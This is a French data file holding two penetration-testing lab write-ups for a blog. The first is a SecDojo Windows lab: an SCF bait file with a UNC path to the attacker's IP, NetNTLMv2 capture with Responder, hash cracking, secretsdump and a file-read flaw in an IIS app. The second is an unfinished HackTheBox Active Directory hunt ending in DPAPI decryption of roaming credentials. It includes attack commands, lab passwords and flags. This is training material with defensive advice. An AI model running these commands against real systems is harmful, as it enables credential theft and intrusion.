# Contenu français pour lwa7ch.github.io

SEC = {
    "slug": "secdojo-windows-lab",
    "shots": "secdojo",
    "platform": "SecDojo",
    "difficulty": "Medium",
    "status": ("ok", "2/2 flags"),
    "date": "2026-12-02",
    "duration": "~2 h",
    "tags": ["smb", "ntlm", "scf", "responder", "iis", "8.3", "lfi"],
    "title": "Deux machines, pas de domaine : du bait SCF au LFI à l'aveugle",
    "subtitle": "Windows Server 2012 R2, workgroup, un partage accessible en écriture via Guest, et une app IIS que personne ne référence. La chaîne gagnante, c'est six petites fuites empilées, pas un exploit.",
    "readtime": "14 min",
    "intro": [
        "Le lab vous donne deux Windows Server 2012 R2 derrière un profil OpenVPN, et rien d'autre. tom sur 10.8.0.100, marphaloush sur 10.8.0.101. Ma première erreur a été de lire « lab Windows » comme « lab Active Directory » : j'ai passé les premières minutes à chercher un DC, des SPN, un domaine. Le scan de ports avait déjà répondu. Ni 88, ni 389, ni 464. Deux serveurs standalone en workgroup, chacun avec sa SAM locale. Une fois ce constat accepté, le lab est tombé en moins de deux heures.",
        "Voici le chemin complet avec les sorties réelles, rendues exactement telles qu'elles sont apparues. Les impasses y sont aussi, parce que sur cette machine elles portent la moitié de la leçon : presque toutes les attaques Windows classiques sont mortes par design, et la chaîne qui marche est un empilement de petites fuites.",
    ],
    "path": ["guest SMB", "partage inscriptible", "bait .scf", "NetNTLMv2", "rockyou", "WinRM", "flag 1", "IIS 8.3", "files.aspx", "lecture de fichier", "flag 2"],
    "sections": [
        {
            "id": "vpn", "title": "Le tunnel d'abord",
            "p": [
                "Étape ennuyeuse, non négociable. Tout ce qui suit suppose 10.8.0.3 sur tun0, et l'adresse VPN change au redémarrage de session, ce qui compte plus tard quand un fichier bait inscrit mon adresse en dur dans un chemin UNC.",
                "Un ping sweep trouve la passerelle, les deux cibles et moi. Rien d'autre de vivant.",
            ],
            "img": ["01-vpn.png"], "cap": "Tunnel monté, les deux cibles répondent. Le profil s'authentifie par certificat, sans user/password.",
            "box": {"type": "note", "title": "Règle que je réapprends sans cesse",
                    "text": "Vérifier le tunnel avant de toucher un outil. Un log OpenVPN qui n'affiche jamais « Initialization Sequence Completed » signifie que chaque résultat collecté après est un mensonge soigneusement archivé."},
        },
        {
            "id": "recon", "title": "Ce que disent les ports",
            "p": [
                "Top-1000 sur les deux machines. tom parle SMB, WinRM et RDP. marphaloush ajoute IIS 8.5 sur le port 80. Aucune des deux n'expose 88 ni 389 : pas de KDC, pas de LDAP, pas de ntds.dit dont rêver. À partir de là, tout est comptes locaux et secrets locaux.",
            ],
            "img": ["02-sweep.png", "03-nmap-tom.png", "04-nmap-101.png"],
            "cap": "Sweep, puis détection de services sur chaque cible. Deux 2012 R2 build 9600, dont une avec une face web.",
        },
        {
            "id": "smb", "title": "Le handshake qui a tout décidé",
            "p": [
                "netexec avec un username vide, c'est le test de personnalité le plus rapide pour une machine Windows. tom : sessions nulles acceptées, Guest activé, signing désactivé, SMBv1 présent. marphaloush : anonymat refusé net, Guest désactivé.",
                "Cette seule ligne de différence structure tout le lab. tom devient la cible de capture, parce qu'une machine qui parle aux anonymes peut se faire nourrir un bait. 101 doit être attaquée par sa face web, ou pas du tout.",
            ],
            "img": ["05-nxc-fingerprint.png"], "cap": "tom accepte la session vide (Null Auth: True), 101 répond STATUS_ACCESS_DENIED.",
        },
        {
            "id": "shares", "title": "Guest peut écrire",
            "p": [
                "Trois shares custom sur tom : compta, deepwin, orga, toutes en READ,WRITE pour la session guest. Le reste, c'est l'ensemble standard admin et IPC. Quand une session anonyme peut déposer des fichiers dans un partage qu'une tâche planifiée parcourt en tant qu'Administrateur, l'attaque SCF est déjà sur la table.",
                "Le partage contenait aussi un file_backup.zip avec un file.scf dedans pointant vers une IP morte, plus des baits d'une session précédente. Le zip, c'est en pratique le lab qui vous montre l'attaque qu'il attend. Le mécanisme ne devient visible qu'avec l'accès admin : une tâche nommée pocSMB tourne toutes les 60 secondes en tant qu'Administrateur, parse chaque .scf de C:\\compta et lit l'IconFile UNC trois fois de suite. Une simulation fidèle d'un utilisateur qui ouvre un dossier partagé.",
            ],
            "img": ["06-nxc-shares.png", "07-smbclient-loot.png"],
            "cap": "En haut : les shares vues par la session guest. En bas : le loot qui explique la mécanique du lab.",
        },
        {
            "id": "bait", "title": "Le bait, octet par octet",
            "p": [
                "Un fichier SCF exige des octets exacts : des fins de ligne CRLF et un chemin UNC à exactement deux antislashs. Ma première tentative en a mis quatre dans le fichier, parce que printf mange la moitié de ce qu'on tape. Un chemin UNC à quatre antislashs est invalide et Windows ne s'authentifie jamais dessus, et le mode d'échec est le silence total.",
            ],
            "cmd": r"""printf '[Shell]\r\nCommand=2\r\nIconFile=\\\\10.8.0.3\\share\icon.ico\r\n[Taskbar]\r\nCommand=ToggleDesktop\r\n' > bait.scf""",
            "img": ["08-bait-scf.png"], "cap": "Le 0d0a en fin de chaque ligne et le 5c5c avant l'IP, voilà tout le truc.",
            "box": {"type": "warn", "title": "xxd avant l'upload, toujours",
                    "text": "Le coût de l'hexdump sauté ici : vingt minutes de Responder en parfaite santé qui n'avait rien à attraper. Les octets étaient faux et rien ne se plaint."},
        },
        {
            "id": "responder", "title": "Responder et ses deux pièges",
            "p": [
                "Deux choses m'ont mordu. D'abord, -w et -P ensemble tuent le process au démarrage : le serveur WPAD et le proxy-auth se conflictent. Ensuite, le stdout redirigé vers un fichier reste bufferisé, donc le log affiche 0 octet pendant que les captures s'empilent dans /usr/share/responder/logs/. Croire les logs de session, pas sa redirection.",
                "En moins de 90 secondes après le dépôt du bait, le log contient un challenge-réponse NetNTLMv2 pour WIN-8EHFSR9B2UL\\Administrator.",
            ],
            "img": ["09-responder.png"], "cap": "La capture. La ligne de hash est exactement ce qu'attend john --format=netntlmv2.",
            "box": {"type": "note", "title": "Pourquoi pas de poisoning LLMNR ici",
                    "text": "Un VPN en mode tun route uniquement de l'unicast ; il ne transporte pas les broadcasts L2 dont vivent LLMNR et NBT-NS. Le seul chemin de capture sur ce lab, c'est un chemin UNC avec votre IP en dur. Si vous attendez du poison sur une interface tun, arrêtez d'attendre."},
        },
        {
            "id": "crack", "title": "Nettoyer les déchets, puis trois secondes de john",
            "p": [
                "Les logs Responder sont pleins de codes de couleur ANSI et de CR. Donnez-les tels quels à john et il imprime « No password hashes loaded » sans autre explication, un message d'erreur franchement hostile. On strippe les caractères de contrôle, on extrait la ligne de hash, on déduplique, et rockyou fait le reste.",
            ],
            "cmd": r"""sudo cat /usr/share/responder/logs/SMB-NTLMv2-SSP-10.8.0.100.txt \
  | tr -d '\r' \
  | sed 's/\x1b\[[0-9;]*m//g' \
  | grep -oP 'Hash\s+:\s+\K.*' \
  | sort -u > h.txt
john --wordlist=/usr/share/wordlists/rockyou.txt --format=netntlmv2 h.txt""",
            "img": ["10-hash-extract.png", "11-john.png"], "cap": "À gauche : le pipeline d'extraction. À droite : le résultat.",
            "box": {"type": "note", "title": "Trois secondes",
                    "text": "P@ssw0rd. Quoi que ce lab enseigne sur les chaînes et les oracles, le premier domino est un problème de politique de mots de passe. C'est presque toujours le cas."},
        },
        {
            "id": "flag1", "title": "WinRM, Pwn3d!, flag 1",
            "p": [
                "netexec affiche (Pwn3d!) quand le compte s'authentifie en WinRM avec des droits administrateur, ce qui signifie aussi que ADMIN$ et C$ sont atteignables. Une commande lit proof.txt sur le bureau.",
            ],
            "img": ["12-winrm-flag1.png"], "cap": "Le marqueur (Pwn3d!) et la première preuve.",
            "flag": "flag_5f7f3df4_cd68_4e78_a313_1f26b24e9d29",
        },
        {
            "id": "post", "title": "Ce que la machine vous donne ensuite",
            "p": [
                "secretsdump démarre RemoteRegistry à distance et extrait la SAM locale, les secrets LSA et les clés DPAPI. La SAM contient Administrator (RID 500) et un compte local LDAM dont le hash NT survit à rockyou et à rockyou+Best64, que j'ai lancés tous les deux pour être sûr. Les secrets LSA livrent un mot de passe de service, ROOT#123, qui ne marche nulle part ailleurs, vérifié aussi, à mes dépens, sur 101.",
                "Mon artefact préféré du lab : un fichier nommé C:\\Program, 3,9 Ko, posé à la racine du disque. C'est le log d'un crash de provisioning OpenVPN, un argument --log \"C:\\Program Files\\...\" coupé sur l'espace. Il fait fuiter l'IP interne du serveur VPN et la topologie. Les configs cassées sont du renseignement.",
            ],
            "img": ["13-secretsdump.png"], "cap": "SAM, secrets LSA (DefaultPassword : ROOT#123), clés DPAPI système.",
        },
        {
            "id": "refus", "title": "marphaloush : la carte des refus",
            "p": [
                "J'ai envoyé sur la deuxième machine tout ce que la première m'avait donné, et j'ai reçu à chaque fois un « non » propre et informatif. Anonyme : STATUS_ACCESS_DENIED. Guest : STATUS_ACCOUNT_DISABLED. Le mot de passe Administrator de tom : STATUS_LOGON_FAILURE. Les codes de statut sont des réponses ; il faut les collectionner au lieu de deviner.",
                "EternalBlue paraissait vivable sur le papier, SMBv1 présent, signing off, 2012 R2, et il est quand même mort, parce que le module exige une session SMBv1 anonyme et l'arbre IPC$, et que 101 refuse les deux. Le « target is not vulnerable » de Metasploit dans cette situation n'est pas un verdict sur le niveau de patch. C'est la constatation que le check n'a pas pu tourner. Un scanner qui ne s'authentifie pas n'a pas d'opinion.",
                "Le relay NTLM de tom vers 101 était tout aussi mort, et je l'ai confirmé plutôt que supposé : un relay exige que la cible possède un compte du même nom avec le même hash NT. En workgroup, les SAM sont indépendantes, donc l'Administrator de 101 a un autre mot de passe, et le compte machine WIN-0CHLK1AJTI8$ n'existe dans aucune SAM locale. Le signing désactivé n'y change rien.",
                "tom a une deuxième carte réseau sur 176.16.183.142/24, et l'ARP montre un voisin en .143, mais toute connexion vers lui timeout depuis l'une ou l'autre machine : firewall inter-VM. Le VPN est la seule route vers 101.",
            ],
            "img": ["14-refus-101.png"], "cap": "Chaque refus avec son code exact. EternalBlue avorte sur la session anonyme dont il a besoin.",
        },
        {
            "id": "shortname", "title": "L'oracle 8.3",
            "p": [
                "La surface web de 101 est presque rien : un site IIS 8.5 qui renvoie un 200 fourre-tout pour chaque Host header, et un dossier curieux /W3SVC2 en 401. Ce nom de dossier est un ID de site IIS, déjà une fuite sur la façon dont la machine a été construite.",
                "Le IIS ShortName Scanner transforme les noms courts 8.3 de NTFS en oracle : des requêtes OPTIONS portant le suffixe magique /~1/.rem répondent de façon mesurablement différente quand un nom court correspondant existe, même derrière le 401. Deux règles sur ce lab : jamais plus de 5 threads à travers le VPN, parce que 20 threads m'ont déjà fait tuer le tunnel côté serveur, et faire confiance à la méthode du scanner, pas aux GET manuels avec *~1*, que le pipeline managé rejette en 400.",
            ],
            "cmd": r"""java -jar iis_shortname_scanner.jar 0 2 "http://10.8.0.101/"   # 0=quiet 2=threads""",
            "img": ["15-shortname.png"], "cap": "Vulnerable, et trois noms courts sortent : DOWNLO~1.ASP, FILES~1.ASP, WEB~1.CON.",
            "box": {"type": "note", "title": "L'extension .ASP est un mensonge",
                    "text": "Les noms 8.3 tronquent l'extension à trois caractères. .ASP peut venir de .asp ou de .aspx. Sur un 2012 R2 sans handler ASP classique, .asp renvoie 404 et .aspx s'exécute. Tester les deux noms longs avant de conclure quoi que ce soit."},
        },
        {
            "id": "lfi", "title": "Marpha lit n'importe quel fichier nommé",
            "p": [
                "files.aspx et download.aspx appartiennent à une petite application nommée Marpha. WebForms, donc chaque POST embarque __VIEWSTATE, __VIEWSTATEGENERATOR et __EVENTVALIDATION, récupérés à frais nouveaux sur le GET à chaque fois. Le champ de saisie est un nom de fichier, et le backend le passe à File.ReadAllLines sans le moindre filtre.",
                "Les messages d'erreur sont la carte. '..\\web.config' répond « Could not find file 'c:\\windows\\system32\\web.config' », ce qui donne le cwd du process (system32) et le fait que le traversal n'est bloqué nulle part. Les chemins relatifs montent, les chemins absolus marchent, et le proof.txt du bureau est à un POST.",
            ],
            "cmd": r"""python3 read.py download.aspx 'C:\Users\Administrator\Desktop\proof.txt'""",
            "img": ["16-aspx-discovery.png", "17-lfi-flag2.png"], "cap": "À gauche : les noms longs .aspx répondent 200 là où .asp fait 404. À droite : la deuxième preuve, imprimée après </html>.",
            "flag": "flag_019127a3_3926_4894_bfbb_ac36f494ff5b",
            "box": {"type": "warn", "title": "Le flag n'est pas dans le formulaire",
                    "text": "Le contenu du fichier est écrit par un Response.Write final, après la balise fermante </html>, pas dans le bloc form. Si vous ne parsez que le form, vous conclurez que l'app est cassée et vous passerez outre. J'ai failli."},
        },
        {
            "id": "deadends", "title": "Impasses, chiffrées",
            "p": [
                "Chaque ligne est un refus avec sa raison. Une impasse sans raison, c'est juste du temps perdu que vous êtes sur le point de reperdre.",
            ],
            "table": [
                ["Réutilisation de mot de passe tom vers 101", "STATUS_LOGON_FAILURE", "les SAM du workgroup sont indépendantes"],
                ["Spray 7 utilisateurs x 16 mots de passe", "0 hit", "lockout off, mais mots de passe locaux solides sur 101"],
                ["EternalBlue", "avorté", "session SMB anonyme et IPC$ tous deux refusés"],
                ["nmap smb-vuln-ms17-010", "silencieux", "le check exige aussi une session"],
                ["Coercition PetitPotam / PrinterBug", "non tentée", "capture le compte machine : ni cassable, ni relatable en workgroup"],
                ["Poisoning LLMNR / NBT-NS", "aucun trafic", "tun ne transporte que de l'unicast"],
                ["Host headers / vhosts", "200 fourre-tout", "un seul site réel sur :80"],
                ["GET sur les noms courts / web.config", "404", "requestFiltering et le handler statique bloquent le 8.3 en GET"],
                ["Crack du hash NT LDAM", "0 hit", "rockyou et Best64 insuffisants, mot de passe généré"],
            ],
        },
        {
            "id": "defense", "title": "Si j'étais le défenseur",
            "p": [
                "Chaque maillon de la chaîne a une correction ennuyeuse, et aucune n'implique d'acheter quoi que ce soit :",
            ],
            "list": [
                "Désactiver Guest et les sessions nulles ; retirer l'écriture Everyone de chaque partage.",
                "Exiger le signing SMB partout ; bloquer le 445/139 sortant des postes pour que les baits UNC n'aient nulle part où aller.",
                "Auditer les tâches planifiées qui parcourent des partages avec des comptes privilégiés.",
                "fsutil 8dot3name set 1 et purger les noms courts existants ; bloquer la séquence ~ dans requestFiltering.",
                "customErrors On : les messages « Could not find file » ont dessiné toute la carte d'attaque.",
                "Whitelister les lectures de fichiers côté serveur ; ne jamais passer un chemin utilisateur à File.ReadAllLines.",
                "Retirer du parc le 2012 R2 et SMBv1.",
            ],
        },
    ],
}

HAN = {
    "slug": "htb-handler",
    "shots": "handler",
    "platform": "HackTheBox",
    "difficulty": "Insane",
    "status": ("wip", "en cours"),
    "date": "2026-11-22",
    "duration": "2 jours",
    "tags": ["active directory", "kerberos", "adcs", "dpapi", "credential roaming", "hmailserver"],
    "title": "Handler : un lab AD insane qui éteint tout le playbook",
    "subtitle": "Un seul credential d'auditeur externe, un domaine durci contre chaque attaque standard, et un certificat de CA qui dort dans LDAP. Flags encore en attente : voici le hunt tel qu'il se tient.",
    "readtime": "18 min",
    "intro": [
        "Handler est un lab Active Directory de tier insane, et ceci n'est pas un tour d'honneur. Au moment de publier, je détiens un accès interne profond à htb-airways.htb et zéro flag. Je publie quand même, pour deux raisons : ce lab est une masterclass de « on désactive chaque mouvement de votre playbook AD habituel », et écrire l'état est ce qui fait démarrer la prochaine session vite.",
        "On commence auditeur externe, ext.dmalik, avec un credential fourni. Le domaine a le NTLM désactivé dans les deux sens, le signing LDAP avec channel binding, le signing SMB, LLMNR off, pas de délégation, pas de gMSA, pas de LAPS, pas de trust. BloodHound revient avec zéro edge abusable pour tout ce que je détiens. Quel que soit le chemin voulu, ce n'est pas un edge de graphe.",
    ],
    "path": ["VPN de la box", "VPN interne (Jake-PC01)", "192.168.37.0/24", "auditeur kerberos-only", "cert roaming dans LDAP", "flags en attente"],
    "sections": [
        {
            "id": "fingerprint", "title": "Quatre ports, dont un est un piège",
            "p": [
                "De l'extérieur, la box expose exactement quatre ports : 135, 445, 593 et 8443. Le 8443 ressemble à du HTTPS et n'en est pas : le handshake TLS meurt en plein vol parce que c'est de l'OpenVPN sur TCP. L'IP de la box tourne à chaque reset, .95.17 à .106.72 sur mes sessions, donc chaque run commence par réécrire le profil avec l'adresse du jour.",
            ],
            "img": ["01-box-fingerprint.png"], "cap": "L'empreinte extérieure complète. Le « TLS cassé » du 8443 est la signature attendue d'OpenVPN.",
        },
        {
            "id": "vpnlayers", "title": "Deux VPN de profondeur",
            "p": [
                "Le réseau interne exige le profil Dmalik-PC01 du zip du lab. Il embarque un certificat client pour Jake-PC01 émis par la CA VPN du lab, et il vous pose en 10.8.0.2 avec une route dans 192.168.37.0/24 : DC01 en .1, SRV01 en .2, SRV02 en .3. Jake-PC01 est une identité machine sans aucun trust AD derrière, ce qui redevient pertinent quand les vhosts web la refusent.",
                "Deux pièges OpenVPN m'ont chacun coûté un redémarrage. La configuration IPv6 poussée tue le daemon dans cet environnement sandboxé, donc les --pull-filter ignore sur route-ipv6 et ifconfig-ipv6 ne sont pas optionnels. Et un pkill qui matche sa propre ligne de commande emporte votre shell avec lui ; le truc des crochets [o]penvpn n'existe pas pour rien.",
            ],
            "cmd": r"""sed 's/vpn\.htb-airways\.htb/<BOX_IP>/g' Dmalik-PC01.ovpn > airways-current.ovpn
sudo openvpn --config airways-current.ovpn --daemon""",
            "img": ["02-vpn-layers.png"], "cap": "Le tunnel interne donne tun1 et la route 192.168.37.0/24.",
        },
        {
            "id": "clock", "title": "Le DC qui vit dans le futur",
            "p": [
                "L'horloge du DC avance vite et continue de dériver, environ cinq minutes toutes les quarante-cinq. Kerberos tolère cinq minutes de skew, pas plus, donc la sync d'horloge devient un rituel avant chaque batch : lire le currentTime du rootDSE en LDAP, calculer l'offset, décaler l'horloge locale, et noter comment la remettre.",
                "faketime et LD_PRELOAD ne vous sauvent pas ici : le python3.13 de ce Kali porte une file capability, et le secure-exec stripte LD_PRELOAD des binaires marqués. Donc horloge système, réversible.",
            ],
            "img": ["03-clock.png"], "cap": "offset 309 secondes à cette mesure ; observé jusqu'à +3692 s.",
        },
        {
            "id": "kerberos", "title": "Kerberos ou rien",
            "p": [
                "La GPO de durcissement désactive le NTLM domain-wide, force le signing LDAP avec channel binding et exige le signing SMB. Chaque outil tourne avec -k et un cache de ticket. Les outils Impacket qui résolvent les hostnames par SMB exigent -dc-host explicite, sinon ils meurent sur un « NTLM is disabled » trompeur.",
                "Un piège a pris du vrai temps à cerner : les outils basés gssapi ignorent complètement KRB5CCNAME sur cette machine, pour la même raison de secure-exec que plus haut. Copier le ccache vers /tmp/krb5cc_$(id -u), le chemin par défaut, est ce qui a fini par rendre le ticket visible à ldap3 et curl.",
            ],
            "cmd": r"""export KRB5_CONFIG=krb5.conf
impacket-getTGT 'HTB-AIRWAYS.HTB/ext.dmalik:HTB-AirwaysAudit2026!' -dc-ip 192.168.37.1
cp ext.dmalik.ccache /tmp/krb5cc_$(id -u)
nxc smb dc01.htb-airways.htb -k --use-kcache""",
            "img": ["04-tgt.png"], "cap": "Le TGT de l'auditeur fonctionne. Noter le DC en Server 2025.",
        },
        {
            "id": "surface", "title": "La vraie surface, une fois dedans",
            "p": [
                "Un scan full ports de DC01 se paie très cher en minutes et se rembourse au centuple : dix-neuf ports ouverts, dont 587, un endpoint hMailServer avec authentification intégrée à l'AD, et 8443 à nouveau, un deuxième endpoint OpenVPN logé sur le DC lui-même. Des services cachés comme ceux-là n'apparaissent qu'avec -p-, et ce deuxième VPN est presque certainement le pivot voulu.",
            ],
            "img": ["05-nmap-dc01.png"], "cap": "La surface complète de DC01. 587 hMailServer et 8443 OpenVPN sont les deux qui comptent.",
            "box": {"type": "note", "title": "SRV01 et SRV02",
                    "text": ".2 est un serveur 2022 avec 445/3389/5985 ; .3 un serveur 2019 avec 445/1433/5985, l'hôte MSSQL dont on kerberoaste le SPN. Aucun des deux n'a donné un seul login valide au compte auditeur."},
        },
        {
            "id": "kerberoast", "title": "Kerberoast : un SPN, pas de RC4",
            "p": [
                "Exactement un compte de service est kerberoastable : svc_sql, titulaire du SPN MSSQL de SRV02. Le KDC refuse le RC4, donc le ticket revient en AES256 seulement, et casser ça sur CPU n'est pas un plan, c'est une façon de griller un portable. L'AS-REP roast ne renvoie personne. Pas de gMSA, aucune délégation. Ce lab a réellement pensé à l'échelle standard.",
            ],
            "cmd": r"""impacket-GetUserSPNs -k -no-pass -dc-host dc01.htb-airways.htb \
  'HTB-AIRWAYS.HTB/ext.dmalik' -request -outputfile kerberoast.txt""",
            "img": ["06-kerberoast.png"], "cap": "Une seule ligne en sortie de GetUserSPNs. AES256 ($krb5tgs$18) uniquement.",
        },
        {
            "id": "bloodhound", "title": "BloodHound dit non",
            "p": [
                "La collecte passe proprement en LDAPS après le refus de signature LDAP, refus qui est déjà un finding en soi. Soixante-six utilisateurs, soixante-dix-huit groupes, quatre GPO, trois machines, zéro trust. Et pour chaque principal que je détiens, ext.dmalik, External-Audit, les groupes audit, helpdesk et all-staff, exactement zéro ACE abusable.",
                "Quand le graphe revient vide sur un domaine durci, c'est une information, pas un échec. Ça veut dire que le chemin vit hors du graphe d'ACL : dans les données, dans les services, dans les certificats. Cette réalisation, c'est là que le hunt a vraiment commencé.",
            ],
            "img": ["07-bloodhound.png"], "cap": "66 utilisateurs, 0 trust, et pas un seul edge abusable pour l'auditeur.",
        },
        {
            "id": "users", "title": "Lire l'annuaire",
            "p": [
                "Avec la lecture LDAP, l'annuaire raconte l'histoire de l'org : des départements, une équipe d'audit interne, des comptes de service, et une paire qui saute aux yeux une fois qu'on sait quoi chercher, w.zhang et w.zhang.adm. L'objet ext.dmalik est exactement ce que le texte promettait : un auditeur externe d'un cabinet partenaire, membre d'un seul groupe, pas d'admincount, rien d'autre.",
            ],
            "img": ["08-ldap-users.png"], "cap": "La fiche de l'auditeur : un groupe, aucun privilège, IT Audit Specialist.",
        },
        {
            "id": "roaming", "title": "Credential roaming, le sujet du lab",
            "p": [
                "L'objet de w.zhang porte msPKIDPAPIMasterKeys et msPKIAccountCredentials. C'est le credential roaming Windows, et ça signifie qu'un certificat émis par la CA et sa clé privée sont stockés dans l'annuaire lui-même, la clé scellée par DPAPI sous le mot de passe de w.zhang. Le certificat est CN=webmail-access, EKU Client Authentication, émis par la CA du domaine, et son nom colle au pattern du template Webmail-ClientAuth. webmail est l'un des vhosts murés du DC.",
                "C'est tout le thème de la box dans un attribut. Le certificat est posé dans LDAP où n'importe quel lecteur authentifié peut le récupérer. La clé privée est la moitié verrouillée, et tout le reste du lab est l'échafaudage autour de son ouverture.",
            ],
            "cmd": r"""python3 ldapq.py '(&(objectClass=user)(sAMAccountName=w.zhang))' msPKIAccountCredentials msPKIDPAPIMasterKeys""",
            "img": ["09-roaming.png"], "cap": "Les attributs roaming : certificat webmail-access plus clé scellée DPAPI.",
        },
        {
            "id": "dpapi", "title": "DPAPI : reconstruire, vérifier, et s'arrêter",
            "p": [
                "Le blob masterkey se reconstruit proprement : 740 octets extraits de l'attribut, parse sans plainte, et DPAPImk2john produit un hash $DPAPImk dont le sel se régénère à l'identique au deuxième passage, preuve que la reconstruction est byte-correcte. Puis la réalité arrive : déchiffrer les clés scellées exige le mot de passe de w.zhang ou la clé de backup DPAPI du domaine, et cette VM casse à 760 candidats par seconde, ce qui met rockyou à environ cinq heures par passe. Impasse, déclarée par écrit, pour que le moi du futur ne la remodule pas.",
            ],
            "img": ["10-dpapimk.png"], "cap": "Le hash $DPAPImk, auto-vérifié par son sel.",
            "box": {"type": "note", "title": "La discipline qui compte en tier insane",
                    "text": "Écrire les impasses avec leur raison. « Le crack est lent » n'est pas une raison. « 760 cand/s en mode 15300, rockyou à ~5 h par hash, aucune raison de croire qu'un compte de service thématique utilise un mot de passe de dictionnaire » est une raison sur laquelle on peut agir."},
        },
        {
            "id": "unlock", "title": "Le mot de passe qui déverrouille tout",
            "p": [
                "L'impasse ci-dessus était honnête pour le hunt, mais elle n'a pas survécu à la semaine : le mot de passe de w.zhang était HelloKitty. Je ne l'ai pas cassé — aucun run de wordlist à 760 candidats par seconde n'atteindrait une telle chaîne à temps — il est venu de l'opérateur, et la bonne réponse à une impasse, c'est de la garder documentée pour qu'au moment où le fait manquant arrive, on sache exactement ce qu'elle ouvre.",
                "Une ligne de pypykatz prend le SID, le mot de passe et le fichier masterkey reconstruit, dérive les prekeys SHA, et déballe le masterkey en une demi-seconde. La clé de 64 octets qu'il imprime est le domaine DPAPI de tout ce que w.zhang a jamais scellé.",
            ],
            "cmd": "python3 -c '\nfrom pypykatz.dpapi.dpapi import DPAPI\nd = DPAPI()\nd.get_prekeys_from_password(\n    \"S-1-5-21-2807179013-311950797-2107105437-5626\",\n    password=\"HelloKitty\")\nmks, _ = d.decrypt_masterkey_file(\"mk_wzhang.bin\")\nprint(\"decrypted:\", mks)'",
            "img": ["14-dpapi-unlock.png"],
            "cap": "masterkey_decrypted= True — le GUID correspond à celui scellé dans LDAP, octet pour octet.",
        },
        {
            "id": "blobs", "title": "Ce qui dormait dans LDAP",
            "p": [
                "Avec la clé masterkey, les trois blobs msPKIAccountCredentials s'ouvrent, et ils sont exactement ce que tout le lab gardait. La première valeur contient un blob DPAPI étiqueté CryptoAPI Private Key, 1348 octets de clair qui commencent par la magie RSA2 — un blob de clé privée RSA-2048 brut, le format classique du conteneur CryptoAPI — suivi d'un blob Export Flag séparé. La deuxième contient Private Key Properties et le matériel de clé du conteneur CNG. La troisième est le conteneur CNG proprement dit.",
                "Le script de harness qui automatise tout ça est une vingtaine de lignes de dpapick3 : parser le fichier masterkey, déchiffrer avec le SID et le mot de passe, scanner chaque source roaming pour le GUID provider DPAPI, déchiffrer chaque blob, et signaler tout ce qui contient du matériel de clé RSA. Le certificat lui-même, CN=webmail-access avec l'EKU Client Authentication, s'apparie avec cette clé : ensemble ils forment un PFX, et un PFX est un certificat client qu'on peut présenter.",
            ],
            "cmd": "python3 decrypt_roaming.py 'HelloKitty'",
            "img": ["15-roaming-blobs.png"],
            "cap": "Les blobs, ouverts. Tout ce qui est scellé sous le GUID 3a9ec83a appartient à la clé webmail-access.",
            "box": {"type": "note", "title": "Pourquoi ce design est tout le lab",
                    "text": "Pas de mot de passe à sprayer, pas de hash à relayer, pas de ticket à forger sur cette box : l'identité est la paire de clés elle-même. DPAPI scellé par le mot de passe de l'utilisateur est la seule route par laquelle cette clé quitte la machine. La chaîne, c'est l'annuaire qui vous dit, discrètement, qui tient la clé de la porte — si vous payez le péage DPAPI."},
        },
        {
            "id": "smtp", "title": "La porte mail",
            "p": [
                "DC01:587 fait tourner hMailServer avec SMTP AUTH intégré à l'AD, et le credential de l'auditeur s'authentifie proprement. Seul le 587 est exposé, les ports mail classiques sont filtrés, et le front webmail est derrière le mur 403, donc c'est le seul service où je suis un utilisateur pleinement authentifié avec une vraie session. Le mail est aussi l'endroit où un certificat nommé webmail-access veut être utilisé.",
            ],
            "img": ["11-smtp.png"], "cap": "250 DC01, AUTH LOGIN, SMTP AUTH SUCCESS en ext.dmalik.",
        },
        {
            "id": "adcs", "title": "ADCS : 35 templates, aucun ESC",
            "p": [
                "certipy cartographie trente-cinq templates. Les trois qui comptent : HTBA-SmartcardLogon (Smartcard Logon plus Client Authentication, exportable, no security extension) avec droits d'enrollment pour w.zhang.adm seulement ; Webmail-ClientAuth (ESS true, Client Authentication) pour les Domain Admins seulement ; et User, que les Domain Users peuvent enroll mais avec un EKU EFS-only qui n'authentifie rien. Le web enrollment est désactivé et ManageCa appartient aux Administrators. Aucun des ESC1 à ESC17 ne s'applique à ce que je détiens.",
                "La disposition des templates se lit comme le endgame du lab dessiné d'avance : w.zhang.adm est le seul compte capable de frapper le certificat smartcard, donc ce qui transforme w.zhang en w.zhang.adm est le vrai puzzle.",
            ],
            "cmd": r"""certipy-ad find -k -no-pass -dc-host dc01.htb-airways.htb -dc-ip 192.168.37.1 -stdout""",
            "img": ["12-adcs.png"], "cap": "Les droits d'enrollment sont la carte : w.zhang.adm tient la porte smartcard.",
        },
        {
            "id": "wall", "title": "Le mur 403",
            "p": [
                "Chaque vhost du DC01, webmail, chat, geo, sts, certauth.sts, renvoie 403 sur chaque chemin, y compris des chemins aléatoires, ce qui en fait une règle d'autorisation au niveau site plutôt que du contenu absent. Il n'y a aucun SPN HTTP dans le domaine, donc le SSO Kerberos over HTTP est hors sujet, et le certificat VPN de Jake-PC01 ne satisfait pas le mur non plus. Le port 80 répond 500 à la racine et 404 ailleurs.",
                "Un 403 qui ne varie jamais est une porte verrouillée avec plaque gravée. certauth.sts est la plaque : quelque chose de l'autre côté authentifie les clients par certificat, et le certificat roaming de LDAP a exactement la forme de la clé.",
            ],
            "img": ["13-web-403.png"], "cap": "403 uniforme sur tous les vhosts : un mur, pas des 404.",
        },
        {
            "id": "deadends", "title": "Impasses, chiffrées",
            "p": [
                "Confirmées et closes, pour que personne ne les remodule, moi y compris :",
            ],
            "table": [
                ["Spray du mot de passe fourni (53 utilisateurs)", "seulement ext.dmalik", "par design"],
                ["WinRM en auditeur sur les trois hôtes", "credentials rejected", "le compte d'audit n'est pas fait pour la gestion"],
                ["Login MSSQL en auditeur", "refusé", "seul svc_sql est un login SQL"],
                ["Chemins ACL / BloodHound", "0 ACE abusable", "graphe durci, vérifié deux fois"],
                ["Délégation, gMSA, LAPS, trusts", "inexistants", "vérifiés, absents par design"],
                ["ADCS ESC1-ESC17", "aucun chemin applicable", "droits de templates w.zhang.adm / DA only"],
                ["cpasswords SYSVOL et scripts", "aucun", "audités, propres"],
                ["Fuzz web, SSO Kerberos, mTLS certificat Jake", "mur 403", "autorisation au niveau site"],
                ["Casser le AES256 de svc_sql ou le DPAPImk", "mort", "résolu après coup : mot de passe fourni par l'opérateur"],
            ],
        },
        {
            "id": "chain", "title": "La chaîne, reconstruite de bout en bout",
            "p": [
